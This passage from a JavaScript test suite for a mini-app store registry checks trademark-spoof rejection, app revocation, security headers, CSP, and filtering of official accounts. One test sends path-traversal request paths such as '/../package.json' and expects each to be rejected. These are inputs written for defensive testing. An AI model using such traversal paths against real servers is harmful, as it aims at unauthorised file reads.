    quantTrustStatus: 'business',
    trustScore: 0.98,
    kycReference: 'qt-nova-1',
    now,
  });

  // Impostor tries to submit a Mini-App colliding with verified QuantOfficial display_name
  const spoofManifest = makeValidManifest({
    app_id: 'novabank-helper',
    version: '1.0.0',
    build_id: '2026.12.10-spoof1',
    display_name: 'NovaBank',
    category: 'finance',
  });
  const spoofSigned = makeSignedSubmission({ manifest: spoofManifest, kid, privateKey, now });
  const spoofSub = svc.submitMiniApp({
    developerId: 'dev-impostor',
    manifest: spoofManifest,
    ...spoofSigned,
    now,
  });
  const spoofScan = svc.runAutomatedScan(spoofSub.submission_id, { now });
  assert.equal(spoofScan.scan_verdict, 'FAIL');
  assert.ok(spoofScan.scan_findings.some((f) => f.code === 'POLICY_TRADEMARK_COLLISION'));

  // Clean app from dev-impostor passes, gets published, then L1_UNLIST hides from discover while runtime check allows existing installs
  const cleanManifest = makeValidManifest({
    app_id: 'unit-converter',
    version: '1.0.0',
    build_id: '2026.12.10-u1',
    display_name: 'UnitConv',
    category: 'utilities',
  });
  const cleanSigned = makeSignedSubmission({ manifest: cleanManifest, kid, privateKey, now });
  const cleanSub = svc.submitMiniApp({
    developerId: 'dev-impostor',
    manifest: cleanManifest,
    ...cleanSigned,
    now,
  });

  // Verify JWS wire header matches QuantMiniBroker contract (alg=EdDSA, typ=application/quantmini+jws)
  const [headerB64] = cleanSub.jws.split('.');
  const decodedHeader = JSON.parse(Buffer.from(headerB64, 'base64url').toString('utf8'));
  assert.equal(decodedHeader.alg, 'EdDSA');
  assert.equal(decodedHeader.typ, 'application/quantmini+jws');
  assert.equal(decodedHeader.kid, kid);

  svc.runAutomatedScan(cleanSub.submission_id, { now });
  svc.enqueueForReview(cleanSub.submission_id, { now });
  svc.reviewSubmission(cleanSub.submission_id, {
    decision: 'APPROVE',
    reviewerId: 'rev-parity-1',
    notes: 'Clean utility Mini-App approved for L1_UNLIST test.',
    now,
  });
  assert.equal(svc.discoverListings({ q: 'UnitConv', now }).total, 1);

  svc.revoke({
    targetType: 'app_id',
    targetId: 'unit-converter',
    level: REVOCATION_LEVELS.L1_UNLIST,
    reason: 'Soft metadata policy notice',
    operators: ['op-policy-1'],
    revokedAt: now,
  });

  assert.equal(svc.discoverListings({ q: 'UnitConv', now }).total, 0);
  const runtimeCheck = svc.checkRevocation({ appId: 'unit-converter', version: '1.0.0' }, { mode: 'runtime' });
  assert.equal(runtimeCheck.revoked, true);
  assert.equal(runtimeCheck.blocked, false);

  store.close();
});

test('8. Web UI static asset serving, hardened security headers, zero-emoji hygiene, and path-traversal protection', async () => {
  const app = createStoreRegistryServer({ dbPath: ':memory:' });
  await new Promise((resolve) => app.server.listen(0, '127.0.0.1', resolve));
  const { port } = app.server.address();
  const baseUrl = `http://127.0.0.1:${port}`;

  const assertCommonSecurityHeaders = (headers) => {
    assert.equal(headers.get('x-content-type-options'), 'nosniff');
    assert.equal(headers.get('x-frame-options'), 'DENY');
    assert.equal(headers.get('referrer-policy'), 'no-referrer');
    assert.equal(headers.get('cross-origin-opener-policy'), 'same-origin');
    assert.equal(headers.get('cross-origin-resource-policy'), 'same-origin');
    assert.ok(headers.get('permissions-policy')?.includes('camera=()'));
  };

  try {
    // 8a. GET / and /index.html serve QuantStore Web UI with strict CSP
    const rootRes = await fetch(`${baseUrl}/`);
    assert.equal(rootRes.status, 200);
    assert.ok(rootRes.headers.get('content-type')?.includes('text/html'));
    assertCommonSecurityHeaders(rootRes.headers);
    const htmlCsp = rootRes.headers.get('content-security-policy') ?? '';
    assert.ok(htmlCsp.includes("default-src 'self'"));
    assert.ok(htmlCsp.includes("script-src 'self'"));
    assert.ok(htmlCsp.includes("style-src 'self'"));
    assert.ok(htmlCsp.includes("object-src 'none'"));
    assert.ok(htmlCsp.includes("frame-ancestors 'none'"));
    assert.ok(htmlCsp.includes("base-uri 'none'"));
    assert.ok(!htmlCsp.includes('unsafe-inline'), 'HTML CSP must forbid unsafe-inline');
    assert.ok(!htmlCsp.includes('unsafe-eval'), 'HTML CSP must forbid unsafe-eval');

    const htmlBody = await rootRes.text();
    assert.ok(htmlBody.includes('id="view-discover"'));
    assert.ok(htmlBody.includes('id="view-official"'));
    assert.ok(htmlBody.includes('id="view-ops"'));
    assert.ok(htmlBody.includes('id="cmdk-modal"'));
    assert.ok(htmlBody.includes('id="consent-modal"'));
    assert.ok(htmlBody.includes('class="mobile-tabbar"'));
    assert.ok(!/\sstyle="/i.test(htmlBody), 'HTML must not contain inline style attributes');

    const indexAliasRes = await fetch(`${baseUrl}/index.html`);
    assert.equal(indexAliasRes.status, 200);
    assert.ok(indexAliasRes.headers.get('content-type')?.includes('text/html'));

    // 8b. Static CSS, ESM app, and SVG favicon
    const cssRes = await fetch(`${baseUrl}/styles.css`);
    assert.equal(cssRes.status, 200);
    assert.ok(cssRes.headers.get('content-type')?.includes('text/css'));
    assertCommonSecurityHeaders(cssRes.headers);
    const cssBody = await cssRes.text();
    assert.ok(cssBody.includes('data-theme="dark"'));
    assert.ok(cssBody.includes('@media (max-width: 767px)'));

    const jsRes = await fetch(`${baseUrl}/app.mjs`);
    assert.equal(jsRes.status, 200);
    assert.ok(jsRes.headers.get('content-type')?.includes('application/javascript'));
    assertCommonSecurityHeaders(jsRes.headers);
    const jsBody = await jsRes.text();
    assert.ok(jsBody.includes('/v1/store/listings'));
    assert.ok(jsBody.includes('/v1/official/accounts'));
    assert.ok(jsBody.includes('/v1/submissions'));
    assert.ok(jsBody.includes('/v1/crl'));
    assert.ok(jsBody.includes('Ed25519 Signature Verified'));
    assert.ok(jsBody.includes('quantchat://mini/'));

    const svgRes = await fetch(`${baseUrl}/favicon.svg`);
    assert.equal(svgRes.status, 200);
    assert.ok(svgRes.headers.get('content-type')?.includes('image/svg+xml'));
    assertCommonSecurityHeaders(svgRes.headers);
    const svgBody = await svgRes.text();
    assert.ok(svgBody.includes('<svg'));

    // 8c. Zero Unicode emojis across all apps/web assets
    const emojiRe = /\p{Extended_Pictographic}/u;
    for (const [label, text] of [
      ['index.html', htmlBody],
      ['styles.css', cssBody],
      ['app.mjs', jsBody],
      ['favicon.svg', svgBody],
    ]) {
      assert.equal(emojiRe.test(text), false, `${label} must contain zero Unicode emojis`);
    }

    // 8d. API responses carry hardened security headers + default-src 'none' CSP
    const healthRes = await fetch(`${baseUrl}/healthz`);
    assert.equal(healthRes.status, 200);
    assertCommonSecurityHeaders(healthRes.headers);
    assert.equal(
      healthRes.headers.get('content-security-policy'),
      "default-src 'none'; frame-ancestors 'none'; base-uri 'none'",
    );

    // 8e. Path traversal attempts are rejected with 404
    for (const badPath of ['/../package.json', '/..%2fpackage.json', '/apps/web/index.html']) {
      const travRes = await fetch(`${baseUrl}${badPath}`);
      assert.equal(travRes.status, 404);
      assertCommonSecurityHeaders(travRes.headers);
    }
  } finally {
    await app.close();
  }
});

test('9. GET /v1/official/accounts lists directory with fail-closed KYC filtering and verified-first ordering', async () => {
  const app = createStoreRegistryServer({ dbPath: ':memory:' });
  await new Promise((resolve) => app.server.listen(0, '127.0.0.1', resolve));
  const { port } = app.server.address();
  const baseUrl = `http://127.0.0.1:${port}`;

  const reqJson = async (method, urlPath, body = null) => {
    const res = await fetch(`${baseUrl}${urlPath}`, {
      method,
      headers: body ? { 'content-type': 'application/json' } : {},
      body: body ? JSON.stringify(body) : undefined,
    });
    return { status: res.status, data: await res.json() };
  };

  try {
    // Create one pending creator and one verified business account
    assert.equal(
      (
        await reqJson('POST', '/v1/official/accounts', {
          account_id: 'off-pending-creator',
          org_id: 'org-creator',
          handle: 'indiecreator',
          display_name: 'Indie Creator Studio',
          account_type: 'creator',
          category: 'education',
        })
      ).status,
      201,
    );

    assert.equal(
      (
        await reqJson('POST', '/v1/official/accounts', {
          account_id: 'off-verified-biz',
          org_id: 'org-biz',
          handle: 'metrobank',
          display_name: 'MetroBank Payments',
          account_type: 'business',
          category: 'finance',
        })
      ).status,
      201,
    );

    assert.equal(
      (
        await reqJson('POST', '/v1/official/accounts/off-verified-biz/trust-sync', {
          quant_trust_status: 'business',
          trust_score: 0.96,
          kyc_reference: 'qt-metro-1',
        })
      ).status,
      200,
    );

    const allRes = await reqJson('GET', '/v1/official/accounts');
    assert.equal(allRes.status, 200);
    assert.equal(allRes.data.count, 2);
    // Verified official floats first
    assert.equal(allRes.data.items[0].account_id, 'off-verified-biz');
    assert.equal(allRes.data.items[0].verified, true);
    assert.equal(allRes.data.items[0].badge_tier, 'VERIFIED_BUSINESS');
    assert.equal(allRes.data.items[1].account_id, 'off-pending-creator');
    assert.equal(allRes.data.items[1].verified, false);
    assert.equal(allRes.data.items[1].badge_tier, 'UNVERIFIED');

    const bizOnly = await reqJson('GET', '/v1/official/accounts?account_type=business&lifecycle_state=VERIFIED_OFFICIAL');
    assert.equal(bizOnly.status, 200);
    assert.equal(bizOnly.data.count, 1);
    assert.equal(bizOnly.data.items[0].handle, 'metrobank');

    const querySearch = await reqJson('GET', '/v1/official/accounts?q=indie');
    assert.equal(querySearch.status, 200);
    assert.equal(querySearch.data.count, 1);
    assert.equal(querySearch.data.items[0].handle, 'indiecreator');
  } finally {
    await app.close();
  }
});


